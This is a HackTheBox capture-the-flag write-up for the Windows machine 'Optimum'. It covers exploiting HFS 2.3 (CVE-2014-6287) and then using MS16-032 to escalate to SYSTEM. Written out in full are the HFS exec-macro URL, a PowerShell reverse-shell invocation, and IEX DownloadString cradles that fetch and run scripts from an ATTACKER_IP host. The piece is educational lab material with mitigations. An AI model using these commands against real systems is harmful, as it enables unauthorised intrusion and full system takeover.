# Optimum — HackTheBox Machine Writeup

## Overview

| Field      | Details              |
|------------|----------------------|
| Platform   | HackTheBox           |
| OS         | Windows              |
| Difficulty | Easy                 |

**Attack Path:**
Web Enumeration → HFS 2.3 RCE (CVE-2014-6287) → Low-Priv Shell → Architecture Check → WES-NG Patch Enumeration → MS16-032 Race Condition → SYSTEM

---

## Enumeration

### Nmap Scan

```bash
nmap -p- -sV -sC -T4 -n -Pn <TARGET_IP>
```

**Results:**

```
80/tcp open  http    HttpFileServer httpd 2.3
```

Only one port open. HTTP is the entire attack surface.

---

## Web Enumeration

### Identifying the Service

Visiting port 80 revealed an **HttpFileServer (HFS) 2.3** interface. The exact version was disclosed at the bottom left of the page under "Server information."

**Key operator habit:** Always read every piece of text on a web page. Version disclosures in footers are the most common way to find the attack path on Easy-rated boxes.

```bash
whatweb http://<TARGET_IP>
```

Confirmed: `HttpFileServer 2.3`

---

## Initial Foothold — HFS RCE (CVE-2014-6287)

### Finding the Exploit

```bash
searchsploit httpfileserver 2.3
```

**Result:**
```
Rejetto HttpFileServer 2.3.x - Remote Command Execution (3) | windows/remote/49125.py
```

Copy it locally:

```bash
searchsploit -m 49125.py
```

### Understanding the Exploit

Reading the exploit before running it revealed the mechanism. HFS 2.3 has a scripting language built in. The `{.+exec|command.}` macro in a search query executes OS commands. The exploit crafts a malicious URL:

```
http://target/?search=%00{.+exec|COMMAND.}
```

**Critical limitation:** This is blind RCE. The command runs on the server but output never returns to you. You cannot simply run `whoami` and see the result. Instead, you use the RCE to make the target connect back to your listener — a reverse shell.

### Generating the Payload

HFS is a 32-bit application. If you spawn PowerShell normally from a 32-bit process, Windows gives you the 32-bit version via SysWOW64 redirection. This causes kernel exploits to silently fail later. Use the `SysNative` path to force a 64-bit shell from the start.

Generate a base64-encoded PowerShell reverse shell from [RevShells](https://www.revshells.com/) (PowerShell Base64 type) with your `ATTACKER_IP` and port 1234.

### Setting Up the Listener

```bash
nc -lvnp 1234
```

### Executing the Exploit

```bash
python3 49125.py <TARGET_IP> 80 'c:\windows\SysNative\WindowsPowershell\v1.0\powershell.exe -e BASE64PAYLOAD'
```

Shell landed as `optimum\kostas`.

---

## Confirming Architecture

The first command after landing any Windows shell:

```powershell
[Environment]::Is64BitProcess
```

**Expected:** `True`

If this returns `False`, all kernel exploits will behave unexpectedly. Respawn using the SysNative path before proceeding.

---

## Post-Exploitation Enumeration

### Token Privilege Check

```powershell
whoami /priv
```

**Output:**
```
SeChangeNotifyPrivilege       Enabled
SeIncreaseWorkingSetPrivilege Disabled
```

No `SeImpersonatePrivilege` present. Potato attacks are ruled out. Move to deeper enumeration.

### Collecting System Information

```powershell
systeminfo
```

Key findings:
- OS: Windows Server 2012 R2 Standard x64
- Build: 9600
- 31 hotfixes installed, all from 2014–2015
- No patches after December 2015

This patch gap from 2016 onwards is the attack surface.

---

## Privilege Escalation

### Patch Enumeration with WES-NG

Save the systeminfo output to a file on Kali, then run WES-NG (Windows Exploit Suggester — Next Gen) to map missing patches to known CVEs:

```bash
git clone https://github.com/bitsadmin/wesng.git
cd wesng
python3 wes.py --update
python3 wes.py ~/systeminfo.txt --impact "Elevation of Privilege" --exploits-only
```

**Methodology for reading the output:**
- Filter by date: patches stop at late 2015, so CVEs from 2016 are the primary targets
- Prefer entries with multiple exploit links — more community verification
- Prefer PowerShell exploits for a PS shell (no compilation needed)

### Identifying the Target CVE

```
Date: 20160308
CVE: CVE-2016-0099
KB: KB3139914
Title: Security Update for Secondary Logon to Address Elevation of Privilege
Exploits: 4 separate exploit-db links
```

**MS16-032** — the missing patch (KB3139914) and four public exploits confirm this is the path.

**Why this CVE:**
1. March 2016 date sits perfectly in the patch gap
2. Four separate public PoCs mean high reliability
3. PowerShell implementation available — no compilation required
4. Precondition check: `Get-Service seclogon` → Running ✓

**What MS16-032 does:** The Windows Secondary Logon service (runs as SYSTEM) has a race condition in how it handles process creation. The exploit creates a suspended process via `CreateProcessWithLogonW`, races two threads to steal a SYSTEM-level token, and when the race is won, resumes a process running as SYSTEM. The `-Command` parameter lets you specify what that SYSTEM process executes.

### Executing MS16-032

Get the Empire version of the exploit (has the `-Command` parameter the original FuzzySec version lacks):

```bash
wget https://raw.githubusercontent.com/EmpireProject/Empire/master/data/module_source/privesc/Invoke-MS16032.ps1 -O empire-ms16032.ps1
```

Create the reverse shell payload:

```bash
nano shell.ps1
# Paste a PS reverse shell one-liner from RevShells (port 4445)
```

Add the invocation at the bottom of the exploit file:

```bash
echo 'Invoke-MS16032 -Command "iex(New-Object Net.WebClient).DownloadString('"'"'http://ATTACKER_IP/shell.ps1'"'"')"' >> empire-ms16032.ps1
```

Start infrastructure:

```bash
python3 -m http.server 80
nc -lvnp 4445
```

Execute from the 64-bit kostas shell:

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://ATTACKER_IP/empire-ms16032.ps1')
```

**Expected output:**
```
[!] Holy handle leak Batman, we have a SYSTEM shell!!
```

Shell landed on port 4445 as `nt authority\system`.

```powershell
type C:\Users\Administrator\Desktop\root.txt
```

---

## Lessons Learned

| Finding | Impact | Mitigation |
|---------|--------|------------|
| HFS version disclosed in footer | Instant exploit identification | Remove version disclosures from production software |
| HFS 2.3 template injection (CVE-2014-6287) | Unauthenticated RCE | Patch or replace EOL software |
| 32-bit process spawning PowerShell | Kernel exploits silently fail | Always verify architecture with `[Environment]::Is64BitProcess` |
| Unpatched Windows Server 2012 R2 (MS16-032) | Local privilege escalation to SYSTEM | Apply patches, especially for End-of-Life OS |
| Secondary Logon service enabled unnecessarily | Expanded attack surface | Disable unnecessary services |

---

## Key Concepts

**Blind RCE vs Interactive Shell:** The HFS exploit executes commands but returns no output. Use it to download and run a reverse shell, creating a two-way interactive connection.

**Process Architecture:** A 32-bit process on 64-bit Windows gets a 32-bit PowerShell via SysWOW64 redirection. Use `c:\windows\SysNative\` to force 64-bit. Always verify with `[Environment]::Is64BitProcess`.

**WES-NG Workflow:** `systeminfo` output → WES-NG → missing KB numbers → CVEs with public exploits → pick by date, exploit count, and format compatibility.

---

## Tools Used

- `nmap` — port and service enumeration
- `whatweb` — web technology fingerprinting
- `searchsploit` — local exploit database search
- `RevShells` — reverse shell payload generation
- `WES-NG` — Windows patch gap analysis
- `netcat` — reverse shell listener
- `Python HTTP server` — payload hosting
